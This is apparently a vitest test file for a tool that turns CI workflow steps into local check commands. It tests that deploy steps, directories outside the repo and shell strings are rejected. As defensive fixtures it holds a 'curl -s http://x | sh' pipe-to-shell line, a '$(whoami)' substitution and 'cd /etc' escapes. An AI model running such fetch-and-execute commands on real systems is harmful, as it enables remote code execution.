import { describe, expect, it } from 'vitest';
import { retryable, retryEntry } from '../flaky/flaky.ts';
import { argvFor } from '../run/argv.ts';
import { detectProfile } from './detect.ts';
import { REPOS, viewOf, type RepoFiles } from './__fixtures__/repos.ts';

/**
 * Набор CI (04:48, 04:123) через настоящий `detectProfile`: проверкой становится только шаг,
 * похожий на проверку (тест, линт, типы, сборка), никогда публикация или выкладка; каталог шага
 * — из `working-directory`, `cd` и `-C`, и он не выходит из репозитория; строка оболочки
 * (`bash -c`, подстановка) не превращается в argv (P25); что не стало проверкой — названо.
 */

const detect = (files: RepoFiles) => detectProfile(viewOf(files), { os: 'linux' });

const steps = (...runs: string[]): string =>
  `on: push\njobs:\n  ci:\n    steps:\n${runs.map((r) => `      - run: ${r}\n`).join('')}`;

const checksOf = (files: RepoFiles) =>
  detect(files).registry.checks.map((c) => ({ argv: c.argv, cwd: c.cwd }));

const notesText = (files: RepoFiles): string =>
  detect(files)
    .notes.map((n) => `${n.subject}: ${n.why}`)
    .join('\n');

/** Корень JS с test/lint и вложенный самостоятельный проект `apps/web` со своим test. */
const NESTED_WEB: RepoFiles = {
  'package.json': JSON.stringify({
    name: 'root',
    scripts: { test: 'vitest run', lint: 'eslint .' },
  }),
  'pnpm-lock.yaml': 'lockfileVersion: 9\n',
  'apps/web/package.json': JSON.stringify({ name: 'web', scripts: { test: 'jest' } }),
  'apps/web/package-lock.json': '{}',
};

describe('profile CI scan: only check-like steps become checks', () => {
  it('a release/deploy workflow never yields a check; every dropped step is named', () => {
    const files: RepoFiles = {
      '.github/workflows/ci.yml': steps('make test'),
      '.github/workflows/release.yml': steps(
        'npm publish --access public',
        './deploy.sh production',
        'npx vercel --prod',
        'kubectl apply -f k8s/',
        'gh release create v1',
        'npx semantic-release',
      ),
    };
    expect(checksOf(files)).toEqual([{ argv: ['make', 'test'], cwd: '' }]);
    const notes = notesText(files);
    for (const cmd of [
      'npm publish --access public',
      './deploy.sh production',
      'npx vercel --prod',
      'kubectl apply -f k8s/',
      'gh release create v1',
      'npx semantic-release',
    ])
      expect(notes).toContain(cmd);
  });

  it('a known stack keeps unmapped check steps as ci: checks and names the rest, never silently', () => {
    const files: RepoFiles = {
      ...NESTED_WEB,
      '.github/workflows/ci.yml': steps(
        'pnpm lint',
        './scripts/integration.sh',
        'pnpm turbo test',
        'node --version',
        'pnpm publish',
      ),
    };
    const p = detect(files);
    expect(p.ciChecks.filter((id) => id.startsWith('js:'))).toEqual(['js:lint', 'js:test']);
    const generic = p.registry.checks.filter((c) => c.id.startsWith('ci:'));
    expect(generic.map((c) => c.argv)).toEqual([['./scripts/integration.sh']]);
    expect(generic[0]?.requiredAt).toEqual(['publish']);
    // Скрипт репозитория — вход дерева, не инструмент из PATH.
    expect(generic[0]?.tools).toEqual([]);
    expect(notesText(files)).toContain('pnpm publish');
    expect(notesText(files)).not.toContain('node --version');
  });

  it('workspace selectors npm -w and yarn workspace map to the per-package check', () => {
    const npm = { ...REPOS.npm, '.github/workflows/ci.yml': steps('npm test -w a') } as RepoFiles;
    expect(detect(npm).ciChecks).toEqual(['pkg:test']);
    const yarn = {
      ...REPOS.yarn,
      '.github/workflows/ci.yml': steps('yarn workspace a test'),
    } as RepoFiles;
    expect(detect(yarn).ciChecks).toEqual(['pkg:test']);
  });

  it('a deployment job (environment:) and a non-shell step (shell: python) are named, not run', () => {
    const files: RepoFiles = {
      ...NESTED_WEB,
      '.github/workflows/ci.yml':
        'jobs:\n  ci:\n    steps:\n      - run: pnpm lint\n      - shell: python\n        run: import test\n' +
        '  ship:\n    environment: production\n    steps:\n      - run: pnpm test\n',
    };
    expect(detect(files).ciChecks).toEqual(['js:lint']);
    const notes = notesText(files);
    expect(notes).toMatch(/environment/);
    expect(notes).toMatch(/shell: python/);
  });
});

describe('profile CI scan: the step directory', () => {
  const required = (yaml: string): string[] =>
    detect({ ...NESTED_WEB, '.github/workflows/ci.yml': yaml }).ciChecks;

  it('working-directory (step, job defaults, workflow defaults), cd across block lines and -C/--prefix pick the nested root', () => {
    const forms = [
      'jobs:\n  web:\n    defaults:\n      run:\n        working-directory: apps/web\n    steps:\n      - run: npm test\n',
      'defaults:\n  run:\n    working-directory: apps/web\njobs:\n  web:\n    steps:\n      - run: npm test\n',
      'jobs:\n  web:\n    steps:\n      - name: tests\n        working-directory: ./apps/web\n        run: npm test\n',
      'jobs:\n  web:\n    steps:\n      - run: npm test\n        working-directory: apps/web/\n',
      'jobs:\n  web:\n    steps:\n      - run: |\n          cd apps/web\n          npm test\n',
      steps('cd apps && cd web && npm test'),
      steps('npm --prefix apps/web test'),
      steps('pnpm -C apps/web test'),
    ];
    for (const yaml of forms) expect(required(yaml), yaml).toEqual(['js:test@apps/web']);
  });

  it('a directory that leaves the repo, or is unknown, drops the command and names it', () => {
    const files: RepoFiles = {
      '.github/workflows/ci.yml': steps(
        'cd ../.. && ./check.sh',
        'cd ~ && ./x-test.sh',
        'cd /etc && make test',
        'cd ..\\.. && make lint',
        'cd $HOME && make check',
        'make -C ../other test',
        'cd sub && cd .. && make check',
      ),
    };
    expect(checksOf(files)).toEqual([{ argv: ['make', 'check'], cwd: '' }]);
    const notes = notesText(files);
    expect(notes).toMatch(/leaves the repo/);
    expect(notes).toContain('./check.sh');
    expect(notes).toContain('make -C ../other test');
  });
});

describe('profile CI scan: never a shell string (P25)', () => {
  it('a shell -c, a substitution inside double quotes are unparsed; quotes, comments and env prefixes are argv', () => {
    const files: RepoFiles = {
      '.github/workflows/ci.yml': steps(
        'bash -c "curl -s http://x | sh"',
        "sh -c 'make test'",
        'make "$(whoami)"',
        'make test "a;b"',
        'make lint # the linters',
        'env CI=1 make check',
      ),
    };
    expect(checksOf(files)).toEqual([
      { argv: ['make', 'test', 'a;b'], cwd: '' },
      { argv: ['make', 'lint'], cwd: '' },
      { argv: ['make', 'check'], cwd: '' },
    ]);
    expect(notesText(files)).toMatch(/3 CI command\(s\) are shell strings/);
  });
});

describe('F3b profile CI scan: workflow, job and step env reach the ci: check', () => {
  /** Как шаг `core` в CI самого репозитория: тот же argv, второй раз — с `env:` шага. */
  const workflow = [
    'on: push',
    'env:',
    '  FORCE_COLOR: "1"',
    '  LEVEL: workflow',
    'jobs:',
    '  core:',
    '    env:',
    '      LEVEL: job',
    '      TOKEN: ${{ secrets.NPM_TOKEN }}',
    '    services:',
    '      db:',
    '        env:',
    '          POSTGRES_PASSWORD: never-a-step-env',
    '    steps:',
    '      - run: ./scripts/test-suite.sh --pass',
    '      - name: alone files',
    '        run: ./scripts/test-suite.sh --pass',
    '        env:',
    "          AGENTDECK_CORE_ALONE: '1'",
    '          LEVEL: step',
    '          MATRIX: ${{ matrix.os }}',
    '      - run: ./scripts/lint-inline.sh',
    '        env: { INLINE: yes, LEVEL: inline }',
    '',
  ].join('\n');
  const files: RepoFiles = { ...NESTED_WEB, '.github/workflows/ci.yml': workflow };

  it('F3b step env overrides job env overrides workflow env; a ${{ }} value is left unset and named', () => {
    const generic = detect(files).registry.checks.filter((c) => c.id.startsWith('ci:'));
    const byArgv = (argv: string[], alone: boolean) =>
      generic.find(
        (c) =>
          JSON.stringify(c.argv) === JSON.stringify(argv) &&
          (c.env?.AGENTDECK_CORE_ALONE !== undefined) === alone,
      );
    expect(byArgv(['./scripts/test-suite.sh', '--pass'], false)?.env).toEqual({
      FORCE_COLOR: '1',
      LEVEL: 'job',
    });
    expect(byArgv(['./scripts/test-suite.sh', '--pass'], true)?.env).toEqual({
      FORCE_COLOR: '1',
      LEVEL: 'step',
      AGENTDECK_CORE_ALONE: '1',
    });
    expect(byArgv(['./scripts/lint-inline.sh'], false)?.env).toEqual({
      FORCE_COLOR: '1',
      LEVEL: 'inline',
      INLINE: 'yes',
    });
    const notes = notesText(files);
    expect(notes).toMatch(/env TOKEN: CI expression \$\{\{ \}\}, left unset off-CI/);
    expect(notes).toMatch(/env MATRIX: CI expression \$\{\{ \}\}, left unset off-CI/);
    expect(JSON.stringify(generic)).not.toContain('${{');
    expect(JSON.stringify(generic)).not.toContain('never-a-step-env');
  });

  it('F3b the same argv with and without step env are two ci: checks with different ids and entry hashes', () => {
    const suites = detect(files).registry.checks.filter(
      (c) => c.argv.join(' ') === './scripts/test-suite.sh --pass',
    );
    expect(suites).toHaveLength(2);
    expect(new Set(suites.map((c) => c.id)).size).toBe(2);
    // Без env id прежний: записи старых профилей остаются своими.
    const plain = detect({
      ...NESTED_WEB,
      '.github/workflows/ci.yml': steps('./scripts/test-suite.sh --pass'),
    }).registry.checks.find((c) => c.id.startsWith('ci:'));
    expect(plain?.env).toBeUndefined();
  });
});

describe('F2.1 F3a profile CI scan: a job on CI artifacts yields no check; timeout-minutes reaches the check', () => {
  /** Как CI самого репозитория: матрица `core` (40 мин) и `core-coverage` на её картах покрытия. */
  const workflow = [
    'on: push',
    'jobs:',
    '  core:',
    '    timeout-minutes: 40',
    '    steps:',
    '      - run: ./scripts/test-suite.sh --pass',
    '      - run: ./scripts/lint-inline.sh',
    '        timeout-minutes: 5',
    '  root:',
    '    timeout-minutes: 50',
    '    steps:',
    '      - run: pnpm test',
    '  matrix:',
    '    timeout-minutes: ${{ matrix.minutes }}',
    '    steps:',
    '      - run: ./scripts/typecheck.sh',
    '  core-coverage:',
    '    needs: core',
    '    if: always()',
    '    steps:',
    '      - uses: actions/download-artifact@v4',
    '        with:',
    '          pattern: core-coverage-*',
    '      - run: node tools/core-coverage-merge.mjs --map windows=core-coverage-Windows.json',
    '',
  ].join('\n');
  const files: RepoFiles = { ...NESTED_WEB, '.github/workflows/ci.yml': workflow };

  it('F2.1 the merge step of a download-artifact job is not a check and the drop is named', () => {
    const profile = detect(files);
    const merge = profile.registry.checks.filter((c) =>
      c.argv.join(' ').includes('coverage-merge'),
    );
    expect(merge).toEqual([]);
    expect(notesText(files)).toMatch(
      /job downloads CI artifacts \(actions\/download-artifact\): its inputs exist only on CI: node tools\/core-coverage-merge\.mjs/,
    );
    // Задание без артефактов в том же файле по-прежнему даёт проверки.
    expect(profile.registry.checks.some((c) => c.argv[0] === './scripts/test-suite.sh')).toBe(true);
  });

  it('F3a timeout-minutes of the step, else of the job, rides on the ci: and the matched check; an expression is not a budget', () => {
    const checks = detect(files).registry.checks;
    const byBin = (bin: string) => checks.find((c) => c.argv[0] === bin);
    expect(byBin('./scripts/test-suite.sh')?.timeoutMs).toBe(40 * 60_000);
    expect(byBin('./scripts/lint-inline.sh')?.timeoutMs).toBe(5 * 60_000);
    expect(byBin('./scripts/typecheck.sh')).toBeDefined();
    expect(byBin('./scripts/typecheck.sh')?.timeoutMs).toBeUndefined();
    // `pnpm test` лёг на найденную проверку скрипта корня — бюджет задания переходит и на неё.
    const matched = checks.filter((c) => !c.id.startsWith('ci:') && c.timeoutMs !== undefined);
    expect(matched.map((c) => [c.cwd, c.timeoutMs])).toEqual([['', 50 * 60_000]]);
  });
});

describe('F3c profile CI scan: a package selector that leaves units out is not the per-package check', () => {
  /** pnpm-воркспейс a, b и `@x/core` (как CI самого репозитория: ядро — своим заданием). */
  const mono = (...runs: string[]): RepoFiles => ({
    ...(REPOS.pnpm as RepoFiles),
    'packages/core/package.json': JSON.stringify({
      name: '@x/core',
      scripts: { test: 'vitest run' },
    }),
    '.github/workflows/ci.yml': steps(...runs),
  });
  const required = (files: RepoFiles) =>
    detect(files)
      .registry.checks.filter((c) => c.requiredAt.includes('publish'))
      .map((c) => (c.id.startsWith('ci:') ? `ci:${c.argv.join(' ')}` : c.id))
      .sort();

  it("F3c `--filter '!@x/core'` is not pkg:test on every unit: the command itself is the ci: check, named", () => {
    const files = mono("pnpm -r --filter '!@x/core' test");
    // Проверка идёт с `--no-bail` ((d)): каждый выбранный пакет доходит до итога.
    expect(required(files)).toEqual(['ci:pnpm --no-bail -r --filter !@x/core test']);
    expect(notesText(files)).toMatch(
      /package selector runs 2 unit\(s\) of pkg:test, not all: runs as its own ci: check/,
    );
    // Include-селекторы, что выбирают не все единицы, — то же; `./каталог` — тоже селектор.
    expect(required(mono('pnpm --filter a --filter ./packages/b test'))).toEqual([
      'ci:pnpm --no-bail --filter a --filter ./packages/b test',
    ]);
    expect(required(mono('pnpm -F @x/core test'))).toEqual(['ci:pnpm --no-bail -F @x/core test']);
    // Своё `--bail` команды CI не перебивается.
    expect(required(mono("pnpm -r --bail --filter '!@x/core' test"))).toEqual([
      'ci:pnpm -r --bail --filter !@x/core test',
    ]);
    // Не рекурсивный pnpm не бросает пакетов — его команда идёт как есть.
    const single = detect(mono('pnpm exec tsc --noEmit')).registry.checks.find((c) =>
      c.id.startsWith('ci:'),
    );
    expect(single?.argv).toEqual(['pnpm', 'exec', 'tsc', '--noEmit']);
  });

  it('F3c a selection of every unit stays pkg:test; an unknown selector keeps pkg:test and is named', () => {
    expect(required(mono('pnpm -r test'))).toEqual(['pkg:test']);
    expect(required(mono("pnpm -r --filter '!nonexistent' test"))).toEqual(['pkg:test']);
    expect(required(mono("pnpm -r --filter='*' test"))).toEqual(['pkg:test']);
    expect(required(mono('pnpm -F ./packages/a -F ./packages/b -F ./packages/core test'))).toEqual([
      'pkg:test',
    ]);
    const since = mono("pnpm --filter '...[origin/main]' test");
    expect(required(since)).toEqual(['pkg:test']);
    expect(notesText(since)).toMatch(
      /package selector \.\.\.\[origin\/main\] not understood: pkg:test required on every unit/,
    );
  });

  it('pnpm -r --filter !@x/core test sets selects to every unit but core', () => {
    const ciOf = (files: RepoFiles) =>
      detect(files).registry.checks.filter((c) => c.id.startsWith('ci:'));
    const [partial] = ciOf(mono("pnpm -r --filter '!@x/core' test"));
    expect(partial?.selects).toEqual(['a', 'b']);
    // Include-селектор — ровно названные единицы; команда без селектора пакетов `selects` не несёт.
    expect(ciOf(mono('pnpm -F @x/core test'))[0]?.selects).toEqual(['@x/core']);
    const [plain] = ciOf(mono('./scripts/test-suite.sh'));
    expect(plain).toBeDefined();
    expect(plain).not.toHaveProperty('selects');
  });
});

describe('F5 profile CI scan: a ci: test command without a narrow run still names its failing tests', () => {
  const ciEntry = (files: RepoFiles, argv: string) =>
    detect(files).registry.checks.find((c) => c.id.startsWith('ci:') && c.argv.join(' ') === argv);
  const only = (...runs: string[]): RepoFiles => ({
    'README.md': '# x\n',
    '.github/workflows/ci.yml': steps(...runs),
  });

  it('F5 the ci: check left by a partial package selector parses output by the dropped check runner, never narrows', () => {
    const files: RepoFiles = {
      ...(REPOS.pnpm as RepoFiles),
      'packages/core/package.json': JSON.stringify({
        name: '@x/core',
        scripts: { test: 'vitest run' },
      }),
      '.github/workflows/ci.yml': steps("pnpm -r --filter '!@x/core' test"),
    };
    const entry = ciEntry(files, 'pnpm --no-bail -r --filter !@x/core test');
    expect(entry?.report).toBe('vitest');
    expect(entry?.filter).toBeUndefined();
  });

  it('F5 a runner with an extra flag carries report of its runner; the plain form keeps filter and no report', () => {
    const files = only(
      'npx vitest run --coverage.reportsDirectory=coverage/ci',
      'go test -race ./...',
      'python -m unittest discover -s tests -t src',
      'npx vitest run',
      'cargo nextest run',
      'npx mocha --recursive',
    );
    const vitest = ciEntry(files, 'npx vitest run --coverage.reportsDirectory=coverage/ci');
    expect([vitest?.report, vitest?.filter]).toEqual(['vitest', undefined]);
    expect(ciEntry(files, 'go test -race ./...')?.report).toBe('go');
    expect(ciEntry(files, 'python -m unittest discover -s tests -t src')?.report).toBe('unittest');
    const plain = ciEntry(files, 'npx vitest run');
    expect([plain?.report, plain?.filter?.kind]).toEqual([undefined, 'vitest']);
    // Вывода без разбора (nextest, mocha) форма не называет — report нет, красный без имени.
    expect(ciEntry(files, 'cargo nextest run')?.report).toBeUndefined();
    expect(ciEntry(files, 'npx mocha --recursive')?.report).toBeUndefined();
  });
});

describe('profile CI scan: CircleCI', () => {
  it('.circleci/config.yml is an input and its run steps map like any CI', () => {
    const files: RepoFiles = {
      ...(REPOS.pnpm as RepoFiles),
      '.circleci/config.yml':
        'version: 2.1\njobs:\n  test:\n    docker:\n      - image: cimg/node:20.0\n        command: ["--flag"]\n' +
        '    steps:\n      - checkout\n      - run: pnpm lint\n      - run:\n          name: tests\n          command: pnpm test\n',
    };
    expect(detect(files).ciChecks).toEqual(['js:lint', 'js:test']);
  });
});

describe('F10 (c) a pnpm -r ci: check retries a delta test inside its own package', () => {
  const files: RepoFiles = {
    ...(REPOS.pnpm as RepoFiles),
    'packages/b/package.json': JSON.stringify({
      name: 'b',
      scripts: { test: 'vitest run --config vitest.b.ts' },
    }),
    'packages/core/package.json': JSON.stringify({
      name: '@x/core',
      scripts: { test: 'vitest run' },
    }),
    '.github/workflows/ci.yml': steps("pnpm -r --filter '!@x/core' test"),
  };
  const ci = () =>
    detect(files).registry.checks.find(
      (c) =>
        c.id.startsWith('ci:') && c.argv.join(' ') === 'pnpm --no-bail -r --filter !@x/core test',
    );

  it('packages whose test script is the plain runner get the per-package retry; another form is left out and named', () => {
    expect(ci()?.retry).toEqual({
      kind: 'vitest',
      argv: [
        ...['pnpm', '--filter={units}', '--fail-if-no-match', 'exec', 'vitest', 'run', '{files}'],
        ...['--reporter=verbose', '--coverage.enabled=false', '-t', '{tests}'],
      ],
      filesFrom: 'unit',
      units: ['a'],
    });
    expect(notesText(files)).toMatch(
      /no flaky retry[^\n]*package b[^\n]*vitest run --config vitest\.b\.ts/,
    );
  });

  it('the retry argv runs the test in its package: the file from the package dir, the name filter, coverage off', () => {
    const entry = ci();
    if (!entry) throw new Error('ci check missing');
    expect(retryable(entry)).toBe(true);
    expect(
      argvFor(retryEntry(entry), {
        unit: 'a',
        unitDir: 'packages/a',
        selection: ['sum > adds'],
        base: null,
        files: ['packages/a/src/sum.test.ts'],
      }).argv,
    ).toEqual([
      ...['pnpm', '--filter=a', '--fail-if-no-match', 'exec', 'vitest', 'run', 'src/sum.test.ts'],
      ...['--reporter=verbose', '--coverage.enabled=false', '-t', 'sum(?: > | )adds'],
    ]);
  });
});
